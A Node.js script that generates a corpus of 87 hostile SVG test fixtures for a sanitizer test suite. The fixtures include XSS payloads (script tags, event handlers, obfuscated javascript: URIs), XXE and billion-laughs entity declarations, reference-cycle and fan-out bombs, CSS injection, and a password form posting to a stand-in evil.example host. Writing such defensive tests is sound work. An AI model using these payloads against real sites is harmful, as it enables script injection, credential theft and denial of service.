#!/usr/bin/env node
/**
 * Generate the hostile fixture corpus checked into tests/fixtures/hostile.
 *
 * Keeping the fixtures on disk (rather than only in TypeScript) lets the
 * Playwright suite feed each file to a real browser through the app's UI and
 * through direct sanitizer calls, and makes the corpus easy to extend.
 *
 * Run: node scripts/gen-fixtures.mjs
 */
import { mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';

const OUT = join(import.meta.dirname, '..', 'tests', 'fixtures', 'hostile');
mkdirSync(OUT, { recursive: true });

const NS = 'xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"';
const wrap = (body, attrs = '') =>
  `<svg ${NS} viewBox="0 0 200 200" width="200" height="200" ${attrs}>${body}</svg>`;

// DOCTYPE fixtures need the declaration before the SVG root, so they are
// emitted verbatim (the `source` field already contains the full document).
const fixtures = [
  // ---------------- script & event ----------------
  ['01-script-inline', '脚本节点', '<script>window.parent.__pwned=1</script><rect x="10" y="10" width="80" height="80" fill="#c33"/>'],
  ['02-script-cdata', '脚本节点', '<script><![CDATA[alert("cdata")]]></script><circle cx="100" cy="100" r="50" fill="#3a6"/>'],
  ['03-script-src', '脚本节点', '<script xlink:href="https://evil.example/x.js"></script><rect width="40" height="40"/>'],
  ['04-event-onload', '事件属性', '<g onload="window.top.__pwned=1"><rect width="100" height="100" fill="#999"/></g>'],
  ['05-event-onclick', '事件属性', '<rect width="100" height="100" fill="#48f" onclick="alert(1)" onmouseover="alert(2)" onfocus="alert(3)"/>'],
  ['06-event-case', '事件属性', '<rect ONLOAD="alert(1)" OnClick="alert(2)" width="60" height="60" fill="#6a0"/>'],
  ['07-event-focusin', '事件属性', '<rect onfocusin="alert(1)" onactivate="alert(2)" width="50" height="50" fill="#a6c"/>'],
  ['08-event-animation', '事件属性', '<rect onbegin="alert(1)" onrepeat="alert(2)" onend="alert(3)" width="50" height="50" fill="#7c0"/>'],

  // ---------------- animation hijack ----------------
  ['09-animate-href', '动画劫持', '<rect id="r" width="80" height="80" fill="#f80"/><animate xlink:href="#r" attributeName="href" values="javascript:alert(1)" dur="1s"/>'],
  ['10-animate-set-event', '动画劫持', '<rect width="60" height="60" fill="#0af"/><set attributeName="onload" to="alert(2)"/>'],
  ['11-animate-transform', '动画劫持', '<g><rect width="60" height="60" fill="#0af"/><animateTransform attributeName="transform" type="rotate" from="0" to="360" dur="2s" onbegin="alert(1)"/></g>'],
  ['12-animate-motion-remote', '动画劫持', '<rect width="40" height="40" fill="#abc"/><animateMotion path="M0,0 L10,10" dur="1s"><mpath xlink:href="https://evil.example/motion.svg#path"/></animateMotion>'],
  ['13-animate-color', '动画劫持', '<rect width="40" height="40" fill="#222"/><animateColor attributeName="fill" values="red;url(javascript:alert(1))" dur="1s"/>'],

  // ---------------- embedded foreign content ----------------
  ['14-foreignobject-html', '外来 HTML', `<foreignObject x="10" y="10" width="180" height="180"><body xmlns="http://www.w3.org/1999/xhtml"><iframe src="https://evil.example/"></iframe><script>alert('fo')</script></body></foreignObject>`],
  ['15-foreignobject-svg', '外来 HTML', '<foreignObject width="100" height="100"><svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg></foreignObject>'],
  ['16-iframe', '嵌入对象', '<iframe src="https://evil.example/frame"></iframe><rect width="50" height="50" fill="#a00"/>'],
  ['17-object-embed', '嵌入对象', '<object data="https://evil.example/x.swf" type="application/x-shockwave-flash"></object><embed src="https://evil.example/y" type="text/html"/>'],
  ['18-meta-refresh', '嵌入对象', '<meta http-equiv="refresh" content="0;url=https://evil.example/"/><rect width="30" height="30"/>'],
  ['19-link-stylesheet', '嵌入对象', '<link rel="stylesheet" href="https://evil.example/x.css"/><rect width="30" height="30"/>'],
  ['20-form-action', '嵌入对象', '<form action="https://evil.example/steal"><input name="password" type="password"/><button type="submit">Go</button></form>'],
  ['21-srcdoc', '嵌入对象', '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;" width="80" height="80"/>'],
  ['22-base-tag', '嵌入对象', '<base href="https://evil.example/"/><rect width="40" height="40"/>'],

  // ---------------- external resources & protocols ----------------
  ['23-image-remote', '外部资源', '<image href="https://evil.example/pixel.png" x="10" y="10" width="150" height="150"/>'],
  ['24-image-relative', '外部资源', '<image xlink:href="/files/evil.svg" width="100" height="100"/>'],
  ['25-image-data-html', '危险协议', '<image href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==" width="80" height="80"/>'],
  ['26-image-data-svg', '危险协议', '<image href="data:image/svg+xml;base64,PHN2Zz48c2NyaXB0PmFsZXJ0KDEpPC9zY3JpcHQ+PC9zdmc+" width="80" height="80"/>'],
  ['27-link-javascript', '危险协议', '<a xlink:href="javascript:alert(document.domain)"><rect width="120" height="60" fill="#e33"/></a>'],
  ['28-link-vbscript', '危险协议', '<a xlink:href="vbscript:msgbox(1)"><circle cx="80" cy="80" r="40" fill="#3c3"/></a>'],
  ['29-link-entity-obfuscated', '危险协议', '<rect href="jav&#x61;script:alert(1)" width="50" height="50" fill="#0f0"/><g xlink:href="&#106;avascript:alert(2)"/>'],
  ['30-use-offsite', '外部资源', '<use href="//evil.example/sprite.svg#icon" width="64" height="64"/>'],
  ['31-use-http', '外部资源', '<use xlink:href="https://evil.example/sprite.svg#p" xlink:show="new" width="100" height="100"/>'],
  ['32-filter-feimage', '外部资源', '<filter id="f"><feImage href="https://evil.example/track.png" result="i"/><feBlend in="SourceGraphic" in2="i" mode="multiply"/></filter><rect width="80" height="80" fill="#f90" filter="url(#f)"/>'],
  ['33-marker-remote', '外部资源', '<path d="M10 10 L150 150" stroke="#000" marker-start="url(https://evil.example/m.svg#a)" stroke-width="3"/>'],
  ['34-clip-remote', '外部资源', '<rect width="100" height="100" fill="#09f" clip-path="url(https://evil.example/c.svg#p)"/>'],

  // ---------------- CSS pollution ----------------
  ['35-css-import', '外部样式', '<style>@import url(https://evil.example/evil.css); .x { fill: red; }</style><rect class="x" width="90" height="90"/>'],
  ['36-css-global-body', '样式穿透', '<style>body { background: red !important; } html { display: none !important; } div { color: #f00; } * { box-sizing: border-box; }</style><rect width="60" height="60" fill="#0c0"/>'],
  ['37-css-escaped-selector', '样式穿透', '<style>\\62 ody { background:#000 } .x\\{position:fixed\\} { opacity:1 }</style><rect width="40" height="40"/>'],
  ['38-css-fixed-overlay', '样式穿透', '<style>.evil { position: fixed; inset: 0; z-index: 2147483647; background: rgba(255,0,0,.25); }</style><rect class="evil" width="10" height="10"/>'],
  ['39-css-behavior', '样式穿透', '<style>.b { behavior: url(#default#time2); } .e { filter: progid:DXImageTransform.Microsoft.gradient(); }</style><rect class="b e" width="50" height="50"/>'],
  ['40-inline-expression', '样式穿透', '<rect width="80" height="80" style="width: expression(alert(1)); background: url(javascript:alert(2)); position: fixed"/>'],
  ['41-inline-cursor', '外部资源', '<rect width="100" height="100" style="cursor: url(https://evil.example/cur.ani), auto; fill: #456"/>'],
  ['42-css-url-remote', '外部资源', '<style>.bg{ fill: url(https://evil.example/g.svg#f); stroke: url(/x.svg#s); }</style><rect class="bg" width="70" height="70"/>'],
  ['43-css-keyframes-escape', '动画劫持', '<style>@keyframes "x {} body{background:red}" { from { opacity: 1 } }</style><rect width="20" height="20"/>'],
  ['44-font-face-remote', '外部字体', '<style>@font-face { font-family: evil; src: url(https://evil.example/evil.woff2); } .t { font-family: evil; }</style><text class="t" x="10" y="40">文本</text>'],
  ['45-css-supports-escape', '样式穿透', '<style>@supports (display:grid) { body { display:none } } @charset "utf-8"; @namespace url(http://www.w3.org/1999/xhtml);</style><rect width="30" height="30"/>'],
  ['46-inline-important', '样式穿透', '<rect width="80" height="80" style="position: fixed !important; top:0; left:0; width:100vw; height:100vh; fill:#0a0"/>'],
  ['47-css-var-chain', '样式穿透', '<style>:root{--x:url(javascript:alert(1))} .v{fill:var(--x)}</style><rect class="v" width="40" height="40"/>'],
  ['48-css-multiple-at', '外部样式', '<style>@import "https://evil.example/a.css"; @import url(//evil.example/b.css); .m{fill:#123}</style><rect class="m" width="30" height="30"/>'],

  // ---------------- CDATA / DTD / entities ----------------
  ['49-cdata-escape', 'CDATA 逃逸', '<style><![CDATA[ .safe{fill:#0a0} ]]]]><![CDATA[><rect onload="alert(1)"/> ]]></style><rect width="40" height="40"/>'],
  ['50-cdata-script', 'CDATA 逃逸', '<desc><![CDATA[</desc><script>alert(1)</script><desc>]]></desc><circle cx="100" cy="100" r="70" fill="#0aa"/>'],
  ['51-doctype-external', 'DTD 实体', `<!DOCTYPE svg SYSTEM "https://evil.example/evil.dtd">${wrap('<rect width="50" height="50" fill="#ccc"/>')}`],
  ['52-entity-laughs', 'DTD 实体', `<!DOCTYPE svg [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;"><!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;">]>${wrap('<text x="10" y="50">&d;</text><rect width="20" height="20"/>')}`],
  ['53-entity-script', 'DTD 实体', `<!DOCTYPE svg [<!ENTITY e "&#60;script&#62;alert(1)&#60;/script&#62;">]>${wrap('<desc>&e;</desc><rect width="40" height="40"/>')}`],
  ['54-pi-stylesheet', '处理指令', '<?xml-stylesheet type="text/css" href="https://evil.example/evil.css"?><rect width="40" height="40" fill="#444"/>'],
  ['55-comment-conditional', '注释注入', '<!--[if IE]><script>alert(1)</script><![endif]--><rect width="30" height="30" fill="#bbb"/>'],

  // ---------------- references: cycles / bombs ----------------
  ['56-self-use-cycle', '环状引用', '<defs><g id="loop"><use href="#loop"/><rect width="20" height="20"/></g></defs><use href="#loop"/>'],
  ['57-two-node-cycle', '环状引用', '<defs><g id="a"><use href="#b"/><rect width="30" height="30" fill="#abc"/></g><g id="b"><use href="#a"/></g></defs><use href="#a" x="50" y="50"/>'],
  ['58-pattern-cycle', '环状引用', '<defs><pattern id="p1" patternUnits="userSpaceOnUse" width="10" height="10"><rect fill="url(#p2)" width="10" height="10"/></pattern><pattern id="p2" patternUnits="userSpaceOnUse" width="10" height="10"><rect fill="url(#p1)" width="10" height="10"/></pattern></defs><rect width="100" height="100" fill="url(#p1)"/>'],
  ['59-mask-cycle', '环状引用', '<defs><mask id="m1"><use href="#m2"/></mask><mask id="m2"><use href="#m1"/></mask></defs><rect width="80" height="80" mask="url(#m1)" fill="#333"/>'],
  ['60-gradient-cycle', '环状引用', '<defs><linearGradient id="g1" xlink:href="#g2"/><linearGradient id="g2" xlink:href="#g1"/></defs><rect width="60" height="60" fill="url(#g1)"/>'],
  ['61-use-fanout-bomb', '引用炸弹', '<defs><g id="b0"><rect width="8" height="8" fill="#333"/></g><g id="b1"><use href="#b0"/><use href="#b0"/><use href="#b0"/><use href="#b0"/><use href="#b0"/><use href="#b0"/></g><g id="b2"><use href="#b1"/><use href="#b1"/><use href="#b1"/><use href="#b1"/><use href="#b1"/><use href="#b1"/></g><g id="b3"><use href="#b2"/><use href="#b2"/><use href="#b2"/><use href="#b2"/><use href="#b2"/><use href="#b2"/></g><g id="b4"><use href="#b3"/><use href="#b3"/><use href="#b3"/><use href="#b3"/><use href="#b3"/><use href="#b3"/></g><g id="b5"><use href="#b4"/><use href="#b4"/><use href="#b4"/><use href="#b4"/><use href="#b4"/><use href="#b4"/></g><g id="b6"><use href="#b5"/><use href="#b5"/><use href="#b5"/><use href="#b5"/><use href="#b5"/><use href="#b5"/></g></defs><use href="#b6"/>'],
  ['62-filter-cycle', '环状引用', '<defs><filter id="f1"><feMerge><feMergeNode in="f2"/></feMerge></filter><filter id="f2"><feMerge><feMergeNode in="f1"/></feMerge></filter></defs><rect width="40" height="40" filter="url(#f1)"/>'],

  // ---------------- namespace / malformed / limits ----------------
  ['63-foreign-namespace', '命名空间', '<foo:evil xmlns:foo="http://evil.example/ns"><rect width="30" height="30"/></foo:evil>'],
  ['64-malformed-close', '畸形文档', '<rect width="50" height="50"><circle r="10" fill="#f00"/></rect >'],
  ['65-unclosed-tag', '畸形文档', '<rect width="50" height="50"><g>'],
  ['66-deep-nest', '资源上限', `${'<g>'.repeat(80)}<rect width="10" height="10"/>${'</g>'.repeat(80)}`],
  ['67-large-text', '资源上限', `<text x="0" y="40">${'A'.repeat(9000)}</text>`],
  ['68-numeric-overflow', '数值溢出', '<rect x="1e999" y="-1e999" width="1e999" height="50" fill="#08f"/><circle r="1e999" fill="#f08"/>'],
  ['69-filter-chain', '滤镜滥用', `<filter id="f">${Array.from({ length: 64 }, () => '<feGaussianBlur stdDeviation="2"/>').join('')}</filter><rect width="60" height="60" fill="#0a8" filter="url(#f)"/>`],
  ['70-duplicate-id', '重复标识', '<defs><linearGradient id="dup"><stop offset="0" stop-color="#000"/></linearGradient><linearGradient id="dup"><stop offset="1" stop-color="#fff"/></linearGradient></defs><rect width="60" height="60" fill="url(#dup)"/>'],
  ['71-xml-namespace-confusion', '命名空间', '<svg xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script></svg>'],
  ['72-double-encoding', '危险协议', '<rect width="40" height="40" href="javascript&#58;alert(1)" fill="#0c0"/>'],
  ['73-html-in-attr', '危险协议', '<g fill="#000" onmouseover="alert(1)"><text x="20" y="40" href="data:text/html,<script>alert(2)</script>">x</text></g>'],
  ['74-whitespace-scheme', '危险协议', '<a xlink:href="java\nscript:alert(1)"><rect width="50" height="50" fill="#e0e"/></a>'],
  ['75-tab-scheme', '危险协议', '<a xlink:href="java\tscript:alert(1)"><rect width="50" height="50" fill="#0ee"/></a>'],
  ['76-data-uri-fill', '不安全 data URI', '<rect width="60" height="60" fill="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="/>'],
  ['77-data-uri-pixel', '不安全 data URI', '<rect width="40" height="40" fill="data:image/png;base64,iVBORw0KGgo=" style="stroke: data:image/svg+xml;base64,PHN2Zz48L3N2Zz4="/>'],
  ['78-css-keyframes-ok', '合规动画', '<style>@keyframes spin { to { transform: rotate(360deg) } } .s { animation: spin 1s infinite; }</style><rect class="s" width="40" height="40" fill="#d0d"/>'],
  ['79-event-many', '事件属性', `<rect ${Array.from({ length: 60 }, (_, i) => `on${['load','click','error','focus','blur','change','input','submit'][i % 8]}="alert(${i})"`).join(' ')} width="40" height="40"/>`],
  ['80-reference-many', '引用炸弹', `<defs><g id="t"><rect width="4" height="4"/></g></defs>${Array.from({ length: 140 }, () => '<use href="#t"/>').join('')}`],
  ['81-xlink-show', '导航劫持', '<defs><g id="sico"><rect width="10" height="10"/></g></defs><use href="#sico" xlink:show="new" xlink:actuate="onRequest" width="40" height="40"/>'],
  ['82-unknown-element', '未知元素', '<div><rect width="20" height="20" fill="#e0e"/></div><section><circle cx="50" cy="50" r="10"/></section>'],
  ['83-xml-declaration', 'XML 声明', `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>${wrap('<rect width="30" height="30" fill="#bbb"/>')}`],
  ['84-near-depth-limit', '资源上限', `${'<g>'.repeat(58)}<rect width="8" height="8"/>${'</g>'.repeat(58)}`],
  ['85-non-svg-root', '非 SVG 根', '<html xmlns="http://www.w3.org/1999/xhtml"><body><svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg></body></html>'],
  ['86-unknown-attributes', '未知属性', '<rect width="40" height="40" fill="#2a9" data-tracking="probe" ping="https://evil.example/p" content="0;url=https://evil.example/" http-equiv="refresh"/>'],
  ['87-xlink-doctype-entity', 'DTD 实体', `<!DOCTYPE svg [<!ENTITY ext SYSTEM "https://evil.example/e.txt">]>${wrap('<rect width="40" height="40" fill="#&ext;"/>')}`],
];

const manifest = [];
for (const [name, category, body, attrs] of fixtures) {
  const source = name === '71-xml-namespace-confusion'
    || name.startsWith('51-doctype')
    || name.startsWith('52-entity')
    || name.startsWith('53-entity')
    || name.startsWith('83-xml-declaration')
    || name.startsWith('85-non-svg-root')
    || name.startsWith('87-xlink-doctype-entity')
    ? body
    : wrap(body, attrs ?? '');
  const file = `${name}.svg`;
  writeFileSync(join(OUT, file), source, 'utf8');
  manifest.push({ name, category, file });
}

writeFileSync(join(OUT, 'manifest.json'), JSON.stringify(manifest, null, 2), 'utf8');
console.log(`wrote ${fixtures.length} fixtures to ${OUT}`);
